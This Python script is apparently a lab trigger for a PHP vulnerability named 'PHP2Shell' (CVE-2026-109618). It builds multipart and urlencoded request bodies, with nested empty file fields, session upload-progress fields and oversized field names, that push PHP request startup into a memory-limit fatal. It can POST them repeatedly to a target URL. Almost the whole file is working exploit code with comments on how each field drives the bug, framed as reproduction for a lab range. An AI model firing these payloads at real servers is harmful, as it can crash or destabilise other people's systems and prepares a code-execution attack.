#!/usr/bin/env python3
"""PHP2Shell (CVE-2026-109618) lab trigger.

Builds the multipart body that pushes request startup into a memory-limit
fatal while an internal hash bucket is half-initialised, then optionally sends
it. It does not attempt code execution: see ../LAB-GUIDE.md for what this
reproduces and what it deliberately leaves out.

Modes
  --check     GET / and print the PHP version the target advertises
  --trigger   build the body and POST it (default: 24 parts, loop until stop)
  --selftest  build the body, parse it back, assert its shape; no network

Only point this at the lab range you built with ../range/build-range.sh.
"""

import argparse
import hashlib
import http.client
import io
import os
import re
import secrets
import sys
import time
from email.parser import BytesParser
from email.policy import HTTP

DEFAULT_BOUNDARY = "----p2slab"


def build_body(parts=24, depth=4, boundary=DEFAULT_BOUNDARY, session_id=None,
               huge_name_bytes=0, progress="p2slab", real_file=False, fill=0):
    """Return (body bytes, content_type).

    Three field shapes, each doing a different job in the chain:
      PHPSESSID                      keeps the session record addressable
      PHP_SESSION_UPLOAD_PROGRESS    makes the session extension run during
                                     multipart parsing (CVE-2026-109619 path)
      files[R00001][a]...[a] with    empty file control: not counted against
      filename=""                    max_file_uploads, but still builds the
                                     six $_FILES arrays, which is the cheap way
                                     to consume memory from a small body
    """
    session_id = session_id or ("p2slab" + secrets.token_hex(8))
    out = io.BytesIO()

    def part(headers, payload=b""):
        out.write(b"--" + boundary.encode() + b"\r\n")
        for k, v in headers:
            out.write(f"{k}: {v}\r\n".encode())
        out.write(b"\r\n")
        out.write(payload)
        out.write(b"\r\n")

    part([("Content-Disposition", 'form-data; name="PHPSESSID"')], session_id.encode())
    part([("Content-Disposition", 'form-data; name="PHP_SESSION_UPLOAD_PROGRESS"')], progress.encode())

    if huge_name_bytes:
        # The urlencoded variant: one field name large enough that copying it
        # into a hash table crosses memory_limit.
        name = "A" * huge_name_bytes
        part([("Content-Disposition", f'form-data; name="{name}"')], b"1")

    if real_file:
        # A genuine file part: this is what makes the session extension publish
        # request-owned state (PS(id), PS(http_session_vars)) during parsing.
        part([("Content-Disposition", 'form-data; name="f"; filename="a.txt"'),
              ("Content-Type", "text/plain")], b"A" * 1024)

    if fill:
        part([("Content-Disposition", 'form-data; name="pad"')], b"P" * fill)

    for i in range(parts):
        name = "files[R%05d]" % i + "[a]" * depth
        part([("Content-Disposition", f'form-data; name="{name}"; filename=""'),
              ("Content-Type", "application/octet-stream")], b"")

    out.write(b"--" + boundary.encode() + b"--\r\n")
    return out.getvalue(), f"multipart/form-data; boundary={boundary}"


def build_urlencoded(huge_name_bytes, boundary=DEFAULT_BOUNDARY):
    """The urlencoded variant: one field name of many megabytes, ending in a
    [x] suffix so PHP takes the nested-array insertion path that counts the
    bucket before it allocates the key."""
    body = (b"=" + bytes(range(0, 32)) + b"\xff" * 64 + b"&a=1&" +
            b"A" * huge_name_bytes + b"[x]=1")
    return body, "application/x-www-form-urlencoded"


def check(url, timeout=10):
    host, port, path = parse_url(url)
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    conn.request("GET", path, headers={"User-Agent": "php2shell-lab/1.0"})
    r = conn.getresponse()
    body = r.read(400).decode("utf-8", "replace").strip()
    print(f"GET {path} -> {r.status} {r.reason}")
    for h in ("Server", "X-Powered-By"):
        if r.getheader(h):
            print(f"  {h}: {r.getheader(h)}")
    print(f"  body: {body[:200]}")
    conn.close()
    return r.status


def parse_url(url):
    m = re.match(r"^(?:http://)?([^/:]+)(?::(\d+))?(/.*)?$", url)
    if not m:
        raise SystemExit(f"cannot parse {url!r}; use http://host:port/path")
    return m.group(1), int(m.group(2) or 80), m.group(3) or "/"


def trigger(url, body, ctype, timeout=30, rounds=1, pause=0.0):
    host, port, path = parse_url(url)
    results = []
    for n in range(rounds):
        conn = http.client.HTTPConnection(host, port, timeout=timeout)
        t0 = time.time()
        try:
            conn.request("POST", path, body=body,
                         headers={"Content-Type": ctype,
                                  "User-Agent": "php2shell-lab/1.0",
                                  "Content-Length": str(len(body))})
            r = conn.getresponse()
            text = r.read(600).decode("utf-8", "replace")
            dt = time.time() - t0
            print(f"[{n+1}/{rounds}] {r.status} {r.reason} in {dt:.2f}s "
                  f"({len(body)} bytes sent)")
            if text.strip():
                print("  body:", text.strip().replace("\r", " ")[:300])
            results.append(("http", r.status, dt))
        except Exception as e:  # connection reset / remote closed are expected
            dt = time.time() - t0
            print(f"[{n+1}/{rounds}] connection failed after {dt:.2f}s: {e!r}")
            results.append(("error", type(e).__name__, dt))
        finally:
            conn.close()
        if pause:
            time.sleep(pause)
    return results


def selftest():
    body, ctype = build_body(parts=5, depth=3, boundary="----test")
    assert ctype == "multipart/form-data; boundary=----test", ctype
    assert body.endswith(b"------test--\r\n"), "terminator missing"
    msg = BytesParser(policy=HTTP).parsebytes(
        b"Content-Type: " + ctype.encode() + b"\r\n\r\n" + body)
    parts = list(msg.iter_parts())
    assert len(parts) == 7, f"expected 7 parts, got {len(parts)}"
    names = [p.get_param("name", header="content-disposition") for p in parts]
    assert names[0] == "PHPSESSID", names
    assert names[1] == "PHP_SESSION_UPLOAD_PROGRESS", names
    assert names[2] == "files[R00000][a][a][a]", names
    assert all(n.startswith("files[R") for n in names[2:]), names
    assert all(p.get_filename() == "" for p in parts[2:]), "empty filename lost"
    for p in parts[2:]:
        assert p.get_payload() == "", "file parts must carry no data"

    big, _ = build_body(parts=0, huge_name_bytes=1000)
    assert b"name=\"" + b"A" * 1000 + b"\"" in big, "huge name not built"
    url, uct = build_urlencoded(2048)
    assert url.endswith(b"[x]=1") and len(url) > 2048, "urlencoded variant wrong"
    assert uct == "application/x-www-form-urlencoded"
    print("selftest ok: 7 parts, nested names, empty filenames, no file data")
    print(f"  body sha256 {hashlib.sha256(body).hexdigest()}")
    print(f"  body bytes  {len(body)}")
    return 0


def main(argv):
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", default="http://127.0.0.1:8080/")
    ap.add_argument("--check", action="store_true")
    ap.add_argument("--trigger", action="store_true")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--parts", type=int, default=24)
    ap.add_argument("--depth", type=int, default=4)
    ap.add_argument("--huge-name-bytes", type=int, default=0)
    ap.add_argument("--real-file", action="store_true",
                    help="include one real file part (drives the session upload-progress path)")
    ap.add_argument("--fill", type=int, default=0,
                    help="append one field of N bytes to force memory exhaustion")
    ap.add_argument("--urlencoded", action="store_true",
                    help="send the urlencoded single-huge-name variant instead of multipart")
    ap.add_argument("--rounds", type=int, default=1)
    ap.add_argument("--pause", type=float, default=0.0)
    ap.add_argument("--timeout", type=float, default=30.0)
    ap.add_argument("--boundary", default=DEFAULT_BOUNDARY)
    a = ap.parse_args(argv)

    if a.selftest:
        return selftest()
    if a.check:
        return 0 if check(a.url, a.timeout) else 1
    if a.trigger:
        if a.urlencoded:
            body, ctype = build_urlencoded(a.huge_name_bytes, a.boundary)
        else:
            body, ctype = build_body(a.parts, a.depth, a.boundary,
                                     huge_name_bytes=a.huge_name_bytes,
                                     real_file=a.real_file, fill=a.fill)
        print(f"body {len(body)} bytes, boundary {a.boundary!r}, "
              f"{a.parts} empty-upload parts at depth {a.depth}")
        trigger(a.url, body, ctype, a.timeout, a.rounds, a.pause)
        return 0
    ap.print_help()
    return 2


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
